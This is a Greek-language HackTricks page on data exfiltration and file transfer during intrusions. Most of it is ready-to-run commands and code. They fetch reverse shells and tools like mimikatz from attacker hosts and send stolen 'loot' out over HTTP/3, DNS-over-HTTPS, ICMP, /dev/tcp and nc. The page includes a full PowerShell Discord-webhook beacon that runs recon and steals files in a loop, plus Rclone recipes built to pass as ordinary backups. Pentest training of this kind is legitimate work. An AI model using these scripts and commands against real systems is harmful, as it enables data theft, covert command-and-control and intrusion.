# Exfiltration

{{#include ../banners/hacktricks-training.md}}

> [!TIP]
> Για ένα παράδειγμα από την αρχή έως το τέλος, όπου γίνεται staging loot στο `C:\Users\Public` και exfiltration με το Rclone, ώστε να μοιάζει με νόμιμα backup, δείτε την παρακάτω ροή εργασίας.

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/dll-hijacking/advanced-html-staged-dll-sideloading.md
{{#endref}}

## Συνήθεις whitelisted domains για exfiltration πληροφοριών

Ελέγξτε το [https://lots-project.com/](https://lots-project.com/) για να βρείτε συνήθεις whitelisted domains που μπορούν να αξιοποιηθούν

## Αντιγραφή\&Επικόλληση Base64

**Linux**

```bash
base64 -w0 <file> #Encode file
base64 -d file #Decode file
```

**Windows**

```
certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll
```

## HTTP

**Linux**

```bash
wget 10.10.14.14:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget 10.10.14.14:8000/tcp_pty_backconnect.py -P /dev/shm
curl 10.10.14.14:8000/shell.py -o /dev/shm/shell.py
fetch 10.10.14.14:8000/shell.py #FreeBSD
```

**Windows**

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/examplefile.pdf C:\downloads\examplefile.pdf

#PS
(New-Object Net.WebClient).DownloadFile("http://10.10.14.2:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")
Invoke-WebRequest "http://10.10.14.2:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://10.10.14.2/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
#OR
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

### Αποστολή αρχείων

- [**SimpleHttpServerWithFileUploads**](https://gist.github.com/UniIsland/3346170)
- [**SimpleHttpServer που εμφανίζει GET και POST (καθώς και headers)**](https://gist.github.com/carlospolop/209ad4ed0e06dd3ad099e2fd0ed73149)
- Python module [uploadserver](https://pypi.org/project/uploadserver/):

```bash
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world

# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
# curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

### **Διακομιστής HTTPS**

```python
# from https://gist.github.com/dergachev/7028596
# taken from http://www.piware.de/2011/01/creating-an-https-server-in-python/
# generate server.xml with the following command:
#    openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes
# run as follows:
#    python simple-https-server.py
# then in your browser, visit:
#    https://localhost:443

### PYTHON 2
import BaseHTTPServer, SimpleHTTPServer
import ssl

httpd = BaseHTTPServer.HTTPServer(('0.0.0.0', 443), SimpleHTTPServer.SimpleHTTPRequestHandler)
httpd.socket = ssl.wrap_socket (httpd.socket, certfile='./server.pem', server_side=True)
httpd.serve_forever()
###

### PYTHON3
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl

httpd = HTTPServer(('0.0.0.0', 443), BaseHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, certfile="./server.pem", server_side=True)
httpd.serve_forever()
###

### USING FLASK
from flask import Flask, redirect, request
from urllib.parse import quote
app = Flask(__name__)
@app.route('/')
def root():
    print(request.get_json())
    return "OK"
if __name__ == "__main__":
    app.run(ssl_context='adhoc', debug=True, host="0.0.0.0", port=8443)
###
```

### HTTP/3 / QUIC

Αν οι έλεγχοι εξερχόμενης κίνησης είναι ρυθμισμένοι για επιθεώρηση κλασικού **TCP/443**, αλλά επιτρέπουν την **UDP/443**, η επιβολή του **HTTP/3** μπορεί να μεταφέρει τη μεταφορά σε **QUIC** αντί για TLS-over-TCP. Το endpoint του επιτιθέμενου χρειάζεται εγγενή υποστήριξη HTTP/3 (για παράδειγμα, ένα reverse proxy ή endpoint μεταφόρτωσης που ήδη διαφημίζει `Alt-Svc: h3`).

```bash
# Strict: fail if QUIC/H3 is not available
curl --http3-only -T loot.7z https://attacker-h3.example/upload

# Opportunistic: prefer H3, but fall back to h2/h1 if QUIC fails
curl --http3 -T loot.7z https://attacker-h3.example/upload

# Learn the server's Alt-Svc advertisement and reuse it
curl --alt-svc /tmp/altsvc.cache https://attacker-h3.example/
curl --alt-svc /tmp/altsvc.cache -T loot.7z https://attacker-h3.example/upload
```

Μια ερευνητική εργασία του 2025 (QUIC-Exfil) διαπίστωσε ότι οι κρυπτογραφημένες κεφαλίδες του QUIC και οι δυναμικές αλλαγές διεύθυνσης μπορούν να δυσκολέψουν την ανίχνευση exfiltration σε επίπεδο firewall σε σύγκριση με κανάλια που βασίζονται σε TLS ή DNS. Επίσης, παρουσίασε μια μέθοδο server-preferred-address που συγκαλύπτει το exfiltration ως μετεγκατάσταση σύνδεσης από την πλευρά του server.<sup>[[9]](#references)</sup>

### Μεταφορτώσεις σε object storage με pre-signed / delegated πρόσβαση

Όταν μπορείτε να δημιουργήσετε ή να αποκτήσετε ένα βραχύβιο **signed URL**, το θύμα χρειάζεται μόνο έναν συνηθισμένο HTTPS client. Έτσι, δεν απαιτείται η εγκατάσταση cloud SDKs ή η χρήση διαπιστευτηρίων μεγάλης διάρκειας στον host.<sup>[[8]](#references)</sup> Μπορεί επίσης να μοιάζει με τη συνηθισμένη κίνηση object storage.

**Linux / macOS (pre-signed `PUT` στο AWS S3)**

```bash
curl -X PUT -T loot.7z \
  -H 'Content-Type: application/octet-stream' \
  'https://bucket.s3.amazonaws.com/case123/loot.7z?<presigned-query>'
```

**Windows PowerShell (προ-υπογεγραμμένο `PUT` AWS S3)**

```powershell
Invoke-WebRequest -Method Put -InFile .\loot.7z `
  -ContentType 'application/octet-stream' `
  -Uri $presignedUrl
```

**Azure Blob SAS URL**

```bash
curl -X PUT --data-binary @loot.7z \
  -H 'x-ms-blob-type: BlockBlob' \
  -H 'Content-Type: application/octet-stream' \
  'https://acct.blob.core.windows.net/container/loot.7z?<sas>'
```

Σημειώσεις:
- Τα pre-signed URLs / SAS tokens συνήθως περιορίζουν το **path**, τη **μέθοδο HTTP** και τη **λήξη ισχύος**.<sup>[[8]](#references)[[10]](#references)</sup>
- Για το Azure Blob `Put Blob`, το `x-ms-blob-type: BlockBlob` είναι υποχρεωτικό.<sup>[[10]](#references)</sup>
- Αυτό το μοτίβο λειτουργεί καλά με το `curl`, το `Invoke-WebRequest` ή οποιοδήποτε custom implant μπορεί να στείλει ένα ακατέργαστο HTTPS `PUT`.

### goshs

Το [goshs](https://github.com/patrickhener/goshs) είναι ένα εναλλακτικό εργαλείο σε ένα μόνο binary για το `python3 -m http.server`.<sup>[[4]](#references)</sup>
Υποστηρίζει μεταφόρτωση, λήψη, WebDAV, SFTP, SMB, TLS, authentication, share links και δυνατότητες OOB συνεργασίας (DNS, SMTP, καταγραφή NTLM hash).<sup>[[4]](#references)</sup>

```bash
# Serve current directory on port 8000
goshs

# Serve with HTTPS (self-signed)
goshs -s -ss

# Serve with basic auth
goshs -b user:password

# Upload-only mode
goshs -uo

# Read-only mode
goshs -ro

# Capture SMB NTLM hashes
goshs -smb -smb-domain CORP

# DNS callback server
goshs -dns -dns-ip 10.10.10.10

# SMTP callback server
goshs -smtp -smtp-domain [REDACTED]

# Tunnel via localhost.run (no port forwarding needed)
goshs -tunnel
```

## Webhooks (Discord/Slack/Teams) για C2 & Data Exfiltration

Τα webhooks είναι HTTPS endpoints μόνο εγγραφής που δέχονται JSON και προαιρετικά τμήματα αρχείων. Συνήθως επιτρέπονται προς αξιόπιστα SaaS domains και δεν απαιτούν OAuth/API keys, γεγονός που τα καθιστά χρήσιμα για beaconing και exfiltration με ελάχιστες απαιτήσεις.<sup>[[5]](#references)[[6]](#references)</sup>

Βασικές ιδέες:
- Endpoint: το Discord χρησιμοποιεί https://discord.com/api/webhooks/<id>/<token>
- POST multipart/form-data με ένα τμήμα με όνομα payload_json που περιέχει {"content":"..."} και προαιρετικά τμήματα αρχείων με όνομα file.
- Μοτίβο κύκλου λειτουργίας operator: περιοδικό beacon -> αναγνώριση καταλόγων -> στοχευμένο file exfil -> dump αναγνώρισης -> αναμονή. Οι απαντήσεις HTTP 204 NoContent/200 OK επιβεβαιώνουν την παράδοση.

PowerShell PoC (Discord):

```powershell
# 1) Configure webhook and optional target file
$webhook = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"
$target  = Join-Path $env:USERPROFILE "Documents\SENSITIVE_FILE.bin"

# 2) Reuse a single HttpClient
$client = [System.Net.Http.HttpClient]::new()

function Send-DiscordText {
    param([string]$Text)
    $payload = @{ content = $Text } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($payload, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] text -> $($resp.StatusCode)"
}

function Send-DiscordFile {
    param([string]$Path, [string]$Name)
    if (-not (Test-Path $Path)) { return }
    $bytes = [System.IO.File]::ReadAllBytes($Path)
    $fileContent = New-Object System.Net.Http.ByteArrayContent(,$bytes)
    $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
    $json = @{ content = ":package: file exfil: $Name" } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($json, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $mp.Add($fileContent, "file", $Name)
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] file $Name -> $($resp.StatusCode)"
}

# 3) Beacon/recon/exfil loop
$ctr = 0
while ($true) {
    $ctr++
    # Beacon
    $beacon = "━━━━━━━━━━━━━━━━━━`n:satellite: Beacon`n```User: $env:USERNAME`nHost: $env:COMPUTERNAME```"
    Send-DiscordText -Text $beacon

    # Every 2nd: quick folder listing
    if ($ctr % 2 -eq 0) {
        $dirs = @("Documents","Desktop","Downloads","Pictures")
        $acc = foreach ($d in $dirs) {
            $p = Join-Path $env:USERPROFILE $d
            $items = Get-ChildItem -Path $p -ErrorAction SilentlyContinue | Select-Object -First 3 -ExpandProperty Name
            if ($items) { "`n$d:`n - " + ($items -join "`n - ") }
        }
        Send-DiscordText -Text (":file_folder: **User Dirs**`n━━━━━━━━━━━━━━━━━━`n```" + ($acc -join "") + "```")
    }

    # Every 3rd: targeted exfil
    if ($ctr % 3 -eq 0) { Send-DiscordFile -Path $target -Name ([IO.Path]::GetFileName($target)) }

    # Every 4th: basic recon
    if ($ctr % 4 -eq 0) {
        $who = whoami
        $ip  = ipconfig | Out-String
        $tmp = Join-Path $env:TEMP "recon.txt"
        "whoami:: $who`r`nIPConfig::`r`n$ip" | Out-File -FilePath $tmp -Encoding utf8
        Send-DiscordFile -Path $tmp -Name "recon.txt"
    }

    Start-Sleep -Seconds 20
}
```

Σημειώσεις:
- Παρόμοια μοτίβα ισχύουν και για άλλες πλατφόρμες συνεργασίας (Slack/Teams) που χρησιμοποιούν incoming webhooks· προσαρμόστε ανάλογα το URL και το JSON schema.
- Για DFIR των artifacts της cache του Discord Desktop και ανάκτηση webhook/API, δείτε τη σχετική σελίδα παρακάτω.<sup>[[7]](#references)</sup>

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/discord-cache-forensics.md
{{#endref}}

## Artifacts μητρώου ως κανάλι επιστροφής

Όταν ο κώδικας εκτελείται ήδη σε worker δημιουργίας build ή τεκμηρίωσης και μπορεί να πιστοποιηθεί σε ένα μητρώο πακέτων, το ίδιο το μητρώο μπορεί να χρησιμοποιηθεί ως κανάλι επιστροφής. Στα παραδείγματα GemStuffer, ένα payload δημιούργησε ένα **νέο gem** με αρχεία αποκρίσεων που είχε ανακτήσει και προσπάθησε να το ανεβάσει μέσω του `/api/v1/gems` του RubyGems· ένα άλλο έγραψε την ανακτημένη απόκριση στο `README.md`, αφαίρεσε τον loader του `.yardopts` και προσπάθησε να δημοσιεύσει μια **νέα έκδοση του ίδιου gem**. Αυτό διαφέρει από ένα hook κατά την εγκατάσταση και απαιτεί έγκυρα διαπιστευτήρια δημοσίευσης και εξερχόμενη πρόσβαση στο μητρώο.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

Μια δεύτερη παραλλαγή χρησιμοποίησε τη **διαμόρφωση webhook του μητρώου ως αποθηκευτικό χώρο**, όχι ως εξερχόμενη callback. Συμπίεσε μια απόκριση με zlib, την κωδικοποίησε σε URL-safe Base64, αφαίρεσε το padding και τη διαχώρισε σε αριθμημένα τμήματα URL, μήκους έως 220 χαρακτήρων. Με ένα key που επιτρέπεται να διαχειρίζεται webhooks, το `POST /api/v1/web_hooks` δέχεται τα `gem_name` και `url`· το `GET /api/v1/web_hooks.json` παραθέτει τα αποθηκευμένα URL για αυτόν τον λογαριασμό. Τα αριθμημένα τμήματα μαζί με έναν δείκτη τέλους επιτρέπουν σε έναν εξουσιοδοτημένο αναγνώστη να ανασυνθέσει τα δεδομένα. Το host `example.com` του παραδείγματος ήταν απλώς ένα placeholder μέσα στην αποθηκευμένη τιμή, όχι ένδειξη λειτουργικού endpoint C2 ή επιτυχούς παράδοσης.<sup>[[13]](#references)[[14]](#references)</sup>

```text
POST /api/v1/web_hooks   gem_name=<owned-gem>&url=https://example.com/A000/<chunk>/
GET  /api/v1/web_hooks.json   # read stored URLs using the same account's key
```

Για το αρχικό [YARD `.yardopts` execution path](../pentesting-web/dependency-confusion.md#related-pattern-package-controlled-documentation-builds), το registry channel αποτελεί μόνο μια πιθανότητα μετά την εκτέλεση. Πρέπει να επιβεβαιωθεί ξεχωριστά ένα επιτυχές `POST` ή κάποιο μεταγενέστερο αναγνώσιμο artifact· τα παραδείγματα που παρατίθενται δείχνουν κυρίως απόπειρες δημοσίευσης και καταχώρισης.<sup>[[12]](#references)[[13]](#references)</sup>

## Rclone (exfiltration μέσω cloud/object storage)

Οι σύγχρονοι operators συχνά κάνουν **stage το loot τοπικά** και στη συνέχεια χρησιμοποιούν το [Rclone](https://rclone.org/) για να κάνουν τη μεταφορά να μοιάζει με μια συνηθισμένη εργασία backup ή sync. Ένα πρακτικό μοτίβο είναι:

1. Ένα κανονικό remote (`s3`, `webdav`, `drive`, `mega`, ...)
2. Ένα wrapper `crypt`, ώστε **τα περιεχόμενα και τα ονόματα αρχείων να κρυπτογραφούνται client-side**
3. Προαιρετικά, ένα wrapper `chunker`, αν ο πάροχος επιβάλλει όρια στο μέγεθος των αντικειμένων ή αν θέλετε μικρότερες μονάδες upload

```bash
# 1) Create the storage backend remote (interactive)
rclone config              # ex: remote

# 2) Wrap it with client-side encryption
rclone config              # ex: secret -> remote:path

# 3) Optional: create a chunker overlay for large objects
rclone config              # ex: overlay -> secret:

# 4) Upload staged data
rclone copy /loot secret:$(hostname)-$(date +%F) \
  --transfers 2 --checkers 2 --bwlimit 4M
# If you created the chunker wrapper, upload to overlay:... instead
```

Σημειώσεις:
- Το `crypt` μπορεί να κρυπτογραφήσει τόσο τα περιεχόμενα όσο και τα ονόματα των αρχείων.<sup>[[3]](#references)</sup>
- Το `chunker` χωρίζει διαφανώς τα μεγάλα αρχεία και τα επανασυνθέτει κατά τη λήψη.<sup>[[11]](#references)</sup>
- Το `rclone.conf` αποθηκεύει τα μυστικά του `crypt` σε **obscured** μορφή, η οποία δεν παρέχει ισχυρή προστασία κατά την αποθήκευση.<sup>[[3]](#references)</sup> Για λειτουργίες μικρής διάρκειας, προτιμήστε ένα ειδικό προσωρινό config και διαγράψτε το στη συνέχεια. Αν πρέπει να το διατηρήσετε για μεγαλύτερο διάστημα, προτιμήστε κρυπτογραφημένο χειρισμό config (`RCLONE_CONFIG_PASS` / `--password-command`) αντί να αφήσετε ένα απλό `rclone.conf` στον δίσκο.<sup>[[11]](#references)</sup>
- Αν ο στόχος συγχρονίζει ήδη **OneDrive**, **Google Drive** ή **Dropbox**, η αντιγραφή loot στον συγχρονισμένο κατάλογο μπορεί να αξιοποιήσει έναν ήδη εγκεκριμένο client, αντί να εγκατασταθεί ένα νέο transfer binary.

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/local-cloud-storage.md
{{#endref}}

## FTP

### Διακομιστής FTP (Python)

```bash
pip3 install pyftpdlib
python3 -m pyftpdlib -p 21
```

### Διακομιστής FTP (NodeJS)

```
sudo npm install -g ftp-srv --save
ftp-srv ftp://0.0.0.0:9876 --root /tmp
```

### Διακομιστής FTP (pure-ftp)

```bash
apt-get update && apt-get install pure-ftp
```

```bash
#Run the following script to configure the FTP server
#!/bin/bash
groupadd ftpgroup
useradd -g ftpgroup -d /dev/null -s /etc ftpuser
pure-pwd useradd fusr -u ftpuser -d /ftphome
pure-pw mkdb
cd /etc/pure-ftpd/auth/
ln -s ../conf/PureDB 60pdb
mkdir -p /ftphome
chown -R ftpuser:ftpgroup /ftphome/
/etc/init.d/pure-ftpd restart
```

### **Windows** πελάτης

```bash
#Work well with python. With pure-ftp use fusr:ftp
echo open 10.11.0.41 21 > ftp.txt
echo USER anonymous >> ftp.txt
echo anonymous >> ftp.txt
echo bin >> ftp.txt
echo GET mimikatz.exe >> ftp.txt
echo bye >> ftp.txt
ftp -n -v -s:ftp.txt
```

## SMB

Kali ως διακομιστής

```bash
kali_op1> impacket-smbserver -smb2support kali `pwd` # Share current directory
kali_op2> smbserver.py -smb2support name /path/folder # Share a folder
#For new Win10 versions
impacket-smbserver -smb2support -user test -password test test `pwd`
```

Ή δημιουργήστε ένα smb share **χρησιμοποιώντας samba**:

```bash
apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb
#Add to the end of /etc/samba/smb.conf this:
[public]
    comment = Samba on Ubuntu
    path = /tmp/smb
    read only = no
    browsable = yes
    guest ok = Yes
#Start samba
service smbd restart
```

Windows

```bash
CMD-Wind> \\10.10.14.14\path\to\exe
CMD-Wind> net use z: \\10.10.14.14\test /user:test test #For SMB using credentials

WindPS-1> New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\10.10.14.9\kali"
WindPS-2> cd new_disk:
```

### goshs
Το [goshs](https://github.com/patrickhener/goshs) είναι μια εναλλακτική λύση σε ένα μόνο binary που διαμοιράζει αρχεία μέσω SMB και συλλέγει NTLM hashes από clients που συνδέονται.<sup>[[4]](#references)</sup>

```bash
# Start SMB server with NTLM hash capture
goshs -smb -smb-domain CORP

# Also works for plain HTTP file serving
goshs
```

## SCP

Ο επιτιθέμενος πρέπει να έχει σε λειτουργία το SSHd.

```bash
scp <username>@<Attacker_IP>:<directory>/<filename>
```

## SSHFS

Αν το θύμα έχει SSH, ο επιτιθέμενος μπορεί να προσαρτήσει έναν κατάλογο από το θύμα στο δικό του σύστημα.

```bash
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions <Target username>@<Target IP address>:<Full path to folder>/ /mnt/sshfs/
```

## NC

```bash
nc -lvnp 4444 > new_file
nc -vn <IP> 4444 < exfil_file
```

## /dev/tcp

### Λήψη αρχείου από το θύμα

```bash
nc -lvnp 80 > file #Inside attacker
cat /path/file > /dev/tcp/10.10.10.10/80 #Inside victim
```

### Μεταφόρτωση αρχείου στο θύμα

```bash
nc -w5 -lvnp 80 < file_to_send.txt # Inside attacker
# Inside victim
exec 6< /dev/tcp/10.10.10.10/4444
cat <&6 > file.txt
```

ευχαριστίες στον **@BinaryShadow\_**

## **ICMP**

```bash
# To exfiltrate the content of a file via pings you can do:
xxd -p -c 4 /path/file/exfil | while read line; do ping -c 1 -p $line <IP attacker>; done
#This will 4bytes per ping packet (you could probably increase this until 16)
```

```python
from scapy.all import *
#This is ippsec receiver created in the HTB machine Mischief
def process_packet(pkt):
    if pkt.haslayer(ICMP):
        if pkt[ICMP].type == 0:
            data = pkt[ICMP].load[-4:] #Read the 4bytes interesting
            print(f"{data.decode('utf-8')}", flush=True, end="")

sniff(iface="tun0", prn=process_packet)
```

## DNS over HTTPS (DoH)

Αν το κλασικό DNS μέσω UDP/53 δημιουργεί πολύ θόρυβο ή είναι αποκλεισμένο, αλλά η εξερχόμενη κίνηση HTTPS επιτρέπεται γενικά, το συνηθισμένο μοτίβο exfiltration μέσω DNS labels μπορεί να ενσωματωθεί σε αιτήματα **DoH** προς έναν δημόσιο resolver. Διατηρήστε κάθε label αρκετά κάτω από το όριο των 63 byte και χρησιμοποιήστε ένα ασφαλές για DNS αλφάβητο, όπως το Base32.

```bash
# Encode -> split into DNS-safe labels -> send via DoH
base32 -w0 /tmp/loot.bin | tr -d '=' | tr 'A-Z' 'a-z' | fold -w32 | \
  nl -nrz -w4 -s. | while read chunk; do
    curl --http2 -s \
      -H 'accept: application/dns-json' \
      "https://dns.google/resolve?name=${chunk}.exf.attacker.tld&type=TXT" \
      >/dev/null
  done
```

Στον authoritative DNS server για το `exf.attacker.tld`, ταξινομήστε τα queries με βάση το αριθμητικό πρόθεμα και ανασυνθέστε τη ροή Base32. Έτσι, η μεταφορά παραμένει μέσα στο HTTPS προς τον resolver, αντί να χρησιμοποιεί το κλασικό DNS μέσω UDP/53.<sup>[[2]](#references)</sup>

Για εργαλεία πλήρους αμφίδρομου DNS tunnel (`iodine`, `dnscat2` κ.λπ.), δείτε [τη σελίδα tunneling](tunneling-and-port-forwarding.md).

## **SMTP**

Αν μπορείτε να στείλετε δεδομένα σε έναν SMTP server, μπορείτε να δημιουργήσετε έναν SMTP server για να λαμβάνετε τα δεδομένα με Python:

```bash
sudo python -m smtpd -n -c DebuggingServer :25
```

### goshs

Το [goshs](https://github.com/patrickhener/goshs) μπορεί να εκκινήσει γρήγορα έναν SMTP server για να καταγράφει email callbacks σε σενάρια OOB exfiltration.<sup>[[4]](#references)</sup>

```bash
# Start SMTP callback server
goshs -smtp -smtp-domain [REDACTED]
```

Τα email που λαμβάνονται και τα callbacks εμφανίζονται απευθείας στην έξοδο του terminal.
Μπορεί να συνδυαστεί με τον DNS callback server για πλήρη κάλυψη OOB:

```bash
# DNS + SMTP combined
goshs -dns -dns-ip 10.10.10.10 -smtp -smtp-domain [REDACTED]
```

## TFTP

Στα XP και 2003 είναι διαθέσιμο από προεπιλογή (στα υπόλοιπα πρέπει να προστεθεί ρητά κατά την εγκατάσταση).

Στο Kali, **εκκινήστε τον διακομιστή TFTP**:

```bash
#I didn't get this options working and I prefer the python option
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/tp/nc.exe /tftp
```

**TFTP server σε Python:**

```bash
pip install ptftpd
ptftpd -p 69 tap0 . # ptftp -p <PORT> <IFACE> <FOLDER>
```

Στο **victim**, συνδεθείτε στον διακομιστή Kali:

```bash
tftp -i <KALI-IP> get nc.exe
```

## PHP

Κατεβάστε ένα αρχείο με ένα PHP oneliner:

```bash
echo "<?php file_put_contents('nameOfFile', fopen('http://192.168.1.102/file', 'r')); ?>" > down2.php
```

## VBScript

```bash
Attacker> python -m SimpleHTTPServer 80
```

**Θύμα**

```bash
echo strUrl = WScript.Arguments.Item(0) > wget.vbs
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs
echo Err.Clear >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs
echo If http Is Nothing Then Set http =CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs
echo http.Open "GET", strURL, False >> wget.vbs
echo http.Send >> wget.vbs
echo varByteArray = http.ResponseBody >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs
echo strData = "" >> wget.vbs
echo strBuffer = "" >> wget.vbs
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs
echo Next >> wget.vbs
echo ts.Close >> wget.vbs
```

```bash
cscript wget.vbs http://10.11.0.5/evil.exe evil.exe
```

## Debug.exe

Το πρόγραμμα `debug.exe` δεν επιτρέπει μόνο την επιθεώρηση δυαδικών αρχείων, αλλά έχει και τη **δυνατότητα να τα αναδημιουργεί από hex**. Αυτό σημαίνει ότι, παρέχοντας το hex ενός δυαδικού αρχείου, το `debug.exe` μπορεί να δημιουργήσει το αρχείο. Ωστόσο, είναι σημαντικό να σημειωθεί ότι το `debug.exe` έχει **περιορισμό: μπορεί να συναρμολογήσει αρχεία μεγέθους έως 64 kb**.<sup>[[1]](#references)</sup>

```bash
# Reduce the size
upx -9 nc.exe
wine exe2bat.exe nc.exe nc.txt
```

Στη συνέχεια, αντιγράψτε και επικολλήστε το κείμενο στο windows-shell και θα δημιουργηθεί ένα αρχείο με όνομα nc.exe.

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Μεταφορά αρχείων στα Windows](https://chryzsh.gitbooks.io/pentestbook/content/transfering_files_to_windows.html)
- [2] [Google Public DNS - DNS-over-HTTPS (DoH)](https://developers.google.com/speed/public-dns/docs/doh)
- [3] [Rclone `crypt` backend](https://rclone.org/crypt/)
- [4] [goshs](https://github.com/patrickhener/goshs)
- [5] [Το Discord ως C2 και τα αποθηκευμένα στην cache ίχνη που αφήνει πίσω](https://www.pentestpartners.com/security-blog/discord-as-a-c2-and-the-cached-evidence-left-behind/)
- [6] [Discord Webhooks – Εκτέλεση Webhook](https://discord.com/developers/docs/resources/webhook#execute-webhook)
- [7] [Discord Forensic Suite (εργαλείο ανάλυσης cache)](https://github.com/jwdfir/discord_cache_parser)
- [8] [Μεταφόρτωση αντικειμένων με presigned URLs - Amazon S3](https://docs.aws.amazon.com/AmazonS3/latest/userguide/PresignedUrlUploadObject.html)
- [9] [QUIC-Exfil: Εκμετάλλευση της λειτουργίας Server Preferred Address του QUIC για την εκτέλεση επιθέσεων εξαγωγής δεδομένων](https://arxiv.org/abs/2505.05292)
- [10] [Put Blob (REST API) - Azure Storage](https://learn.microsoft.com/en-us/rest/api/storageservices/put-blob)
- [11] [Τεκμηρίωση του Rclone](https://rclone.org/docs/#configuration-encryption)
- [12] [RubyHack – Έρευνα για τα RubyGems και RubyDoc](https://www.rubyhack.ai/)
- [13] [JFrog Security Research – Ανάλυση του GemStuffer](https://research.jfrog.com/post/gemstuffer-openai-rubygems)
- [14] [RubyGems.org API – Μέθοδοι για gems και webhooks](https://guides.rubygems.org/rubygems-org-api/)

{{#include ../banners/hacktricks-training.md}}
